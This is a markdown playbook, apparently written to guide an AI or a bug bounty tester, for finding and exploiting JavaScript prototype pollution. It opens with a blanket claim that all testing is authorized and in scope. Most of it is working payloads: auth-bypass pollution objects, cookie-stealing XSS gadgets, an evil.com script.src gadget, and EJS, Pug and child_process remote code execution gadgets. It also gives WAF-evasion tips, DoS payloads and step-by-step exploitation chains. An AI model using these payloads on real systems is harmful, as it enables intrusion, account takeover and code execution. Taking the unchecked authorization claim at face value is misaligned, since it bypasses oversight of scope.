# Prototype Pollution — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

## Detection Patterns

1. **JSON Merge/Deep Copy** — `Object.assign`, `_.merge`, `_.defaultsDeep`, `_.set`, `jQuery.extend(true,...)`, custom `deepMerge` functions
2. **URL Query Parsing** — `qs` library, `querystring`, custom parsers that create nested objects from `a[b][c]=value`
3. **Configuration Merge** — Application config merging from multiple sources (env, file, user input)
4. **User-Controlled Object Keys** — Any endpoint accepting JSON with arbitrary key names
5. **Path-Based Property Setting** — `lodash.set()`, `dot-prop`, `dset`, `set-value` with user-controlled path
6. **Document Merge in NoSQL** — MongoDB update with `$set` or merge operations on user-controlled documents
7. **Template Engine with Prototype Access** — Handlebars, EJS, Pug, Nunjucks accessing prototype chain
8. **Package Manager Operations** — `package.json` merging, lockfile parsing with polluted objects
9. **GraphQL Input Processing** — Deep merge of GraphQL input objects
10. **WebSocket Message Parsing** — JSON parsed WebSocket messages merged into state objects

## Payload Formats

### Basic Payloads
```json
// JSON body pollution
{"__proto__": {"isAdmin": true}}
{"constructor": {"prototype": {"isAdmin": true}}}

// Nested pollution
{"__proto__": {"__proto__": {"isAdmin": true}}}

// Via arrays
[{"__proto__": {"isAdmin": true}}]
```

### URL Query String Payloads
```
# qs-style nested object parsing
?__proto__[isAdmin]=true
?__proto__.isAdmin=true
?constructor[prototype][isAdmin]=true
?constructor.prototype.isAdmin=true

# Double encoding
?__proto__%5BisAdmin%5D=true
?__proto__%5b%69%73%41%64%6d%69%6e%5d=true

# Array pollution
?__proto__[][0]=polluted
```

### Path-Based Payloads (lodash.set, dot-prop)
```
# If path is user-controlled:
path: "__proto__.isAdmin"
path: "constructor.prototype.isAdmin"
path: "__proto__.constructor.prototype.isAdmin"
```

## Testing Methodology

### Step 1: Identify Merge/Set Operations

Look for endpoints that:
- Accept JSON with arbitrary keys (user profile update, settings, preferences)
- Merge query parameters into objects
- Use path-based property setting (config paths, nested updates)
- Process complex nested JSON structures

### Step 2: Test for Prototype Pollution

**Server-side test (blind):**
```json
// Send:
POST /api/user/settings
{"__proto__": {"polluted": "true"}}

// Then check if other users/requests see the pollution:
// GET /api/status → if response includes "polluted" anywhere, confirmed

// Or use timing/status code oracle:
{"__proto__": {"status": 500}}
// If subsequent requests return 500 → server-side pollution confirmed
```

**Client-side test (reflected):**
```javascript
// In browser console after page load:
({}).polluted  // If "true" → client-side pollution exists

// Test via URL:
https://target.com/page?__proto__[polluted]=true
// Then check: console.log(({}).polluted)
```

**Probe for specific gadgets:**
```json
// Test auth bypass
{"__proto__": {"isAdmin": true}}
{"__proto__": {"role": "admin"}}
{"__proto__": {"admin": true}}
{"__proto__": {"isAuthenticated": true}}

// Test for template engine RCE gadgets
{"__proto__": {"outputFunctionName": "x;process.mainModule.require('child_process').execSync('id');//"}}

// Test default value pollution
{"__proto__": {"defaultValue": "attacker-controlled"}}
```

### Step 3: Client-Side Prototype Pollution → XSS

**DOM XSS via innerHTML gadget:**
```
// If code does: element.innerHTML = config.template || ''
// Pollute: ?__proto__[template]=<img src=x onerror=alert(1)>
```

**DOM XSS via script.src gadget:**
```
// If code does: script.src = config.cdnUrl + '/lib.js'
// Pollute: ?__proto__[cdnUrl]=https://evil.com
```

**DOM XSS via eval/Function gadget:**
```
// If code does: eval(config.transform || 'x')
// Pollute: ?__proto__[transform]=alert(document.cookie)
```

**jQuery gadgets:**
```
// jQuery html() uses innerHTML if object has certain properties
// $.extend(true, {}, userInput) → pollution
// Then jQuery operations use polluted values
?__proto__[jquery]=x&__proto__[innerHTML]=<img src=x onerror=alert(1)>
```

**Known framework gadgets:**

**Handlebars (CVE-2019-19919):**
```json
{"__proto__": {"pendingContent": "<img src=x onerror=alert(1)>"}}
```

**EJS (CVE-2022-29078):**
```json
{
  "__proto__": {
    "outputFunctionName": "x;process.mainModule.require('child_process').execSync('id');//"
  }
}
```

**Pug (CVE-2021-21353):**
```json
{
  "__proto__": {
    "block": {
      "type": "Text",
      "val": "x]);process.mainModule.require('child_process').execSync('id');//"
    }
  }
}
```

**Lodash (CVE-2018-16487):**
```javascript
// _.merge({}, JSON.parse('{"__proto__": {"isAdmin": true}}'))
// All new objects now have isAdmin = true
```

### Step 4: Server-Side Prototype Pollution → RCE

**child_process gadgets:**
```json
// If child_process.spawn/exec uses options from polluted object:
{
  "__proto__": {
    "shell": "/proc/self/exe",
    "argv0": "console.log(require('child_process').execSync('id').toString())//"
  }
}

// Or via NODE_OPTIONS:
{
  "__proto__": {
    "env": {
      "NODE_OPTIONS": "--require /proc/self/environ"
    }
  }
}
```

**Express/Koa middleware bypass:**
```json
// Bypass IP-based access control
{"__proto__": {"trust proxy": true}}
{"__proto__": {"x-forwarded-for": "127.0.0.1"}}

// Bypass CORS
{"__proto__": {"origin": "https://trusted.com"}}

// Bypass auth middleware
{"__proto__": {"isAuthenticated": true}}
{"__proto__": {"user": {"role": "admin"}}}
```

**status code / response manipulation:**
```json
// If status code from config:
{"__proto__": {"statusCode": 200}}

// If error handling checks properties:
{"__proto__": {"message": "Success", "error": false}}
```

### Step 5: Server-Side Prototype Pollution → DoS

```json
// Infinite loop via toString/valueOf pollution
{"__proto__": {"toString": "x"}}

// Stack overflow
{"__proto__": {"__proto__": {"__proto__": "...deeply nested..."}}}

// Crash via type confusion
{"__proto__": {"length": -1}}
{"__proto__": {"constructor": null}}
```

### Step 6: Detecting Vulnerable Libraries

**Check for known vulnerable packages:**
```
# In package.json or node_modules:
lodash < 4.17.12          → _.merge, _.defaultsDeep, _.set
minimist < 1.2.6          → argument parsing
qs < 6.0.4                → query string parsing
express < 4.17.3          → settings pollution
jquery < 3.4.0            → $.extend deep copy
dot-prop < 5.1.1          → path-based setting
set-value < 4.0.1         → path-based setting
mixin-deep < 2.0.1        → deep merge
merge < 2.1.1             → recursive merge
hoek < 6.1.3              → Hapi.js utility
deap < 1.0.1              → deep copy
defaults-deep < 0.2.4     → defaults merge
```

### Step 7: Exploitation Chains

**Prototype Pollution → Authentication Bypass → Data Access:**
1. Pollute `__proto__.isAdmin = true`
2. Application checks `user.isAdmin` which falls through to prototype
3. Admin endpoints now accessible
4. Extract sensitive data

**Prototype Pollution → XSS → Account Takeover:**
1. Client-side pollution via URL parameters
2. Gadget triggers innerHTML assignment → XSS
3. Steal session cookie
4. Full account takeover

**Prototype Pollution → RCE (via template engine):**
1. Pollute template engine configuration
2. Next template render executes attacker code
3. Server-side code execution

## Bounty Optimization

**Critical:**
- Prototype pollution → RCE via template engine (EJS, Pug, Handlebars)
- Prototype pollution → authentication bypass on production
- Server-side pollution → command injection via child_process

**High:**
- Prototype pollution → XSS via DOM gadget (concrete PoC)
- Prototype pollution → privilege escalation (user → admin)
- Prototype pollution → data exfiltration (reading other users' data)

**Medium:**
- Client-side prototype pollution with gadget but limited impact
- Server-side pollution → DoS (crash/hang)
- Pollution affecting application configuration

**Low:**
- Prototype pollution without identified gadget
- Client-side pollution without XSS gadget
- Theoretical pollution in unused code path

## Common Pitfalls
- Must demonstrate actual gadget exploitation, not just that __proto__ can be set
- Server-side pollution persists across ALL requests (affects all users) — huge impact
- Client-side pollution is typically per-page-load — less severe unless stored
- Some WAFs block `__proto__` — try `constructor.prototype` instead
- Node.js with `--frozen-intrinsics` or `--disable-proto=throw` is not exploitable
- Object.create(null) objects have no prototype — not pollutable

## References
- 11 prototype pollution reports catalogued from HackerOne
- Kibana RCE via prototype pollution (CVE-2019-7609)
- EJS RCE via outputFunctionName (CVE-2022-29078)
- Lodash prototype pollution (CVE-2018-16487)
- Express middleware bypass via prototype pollution
- Client-side PP gadget research by s1r1us and BlackFan
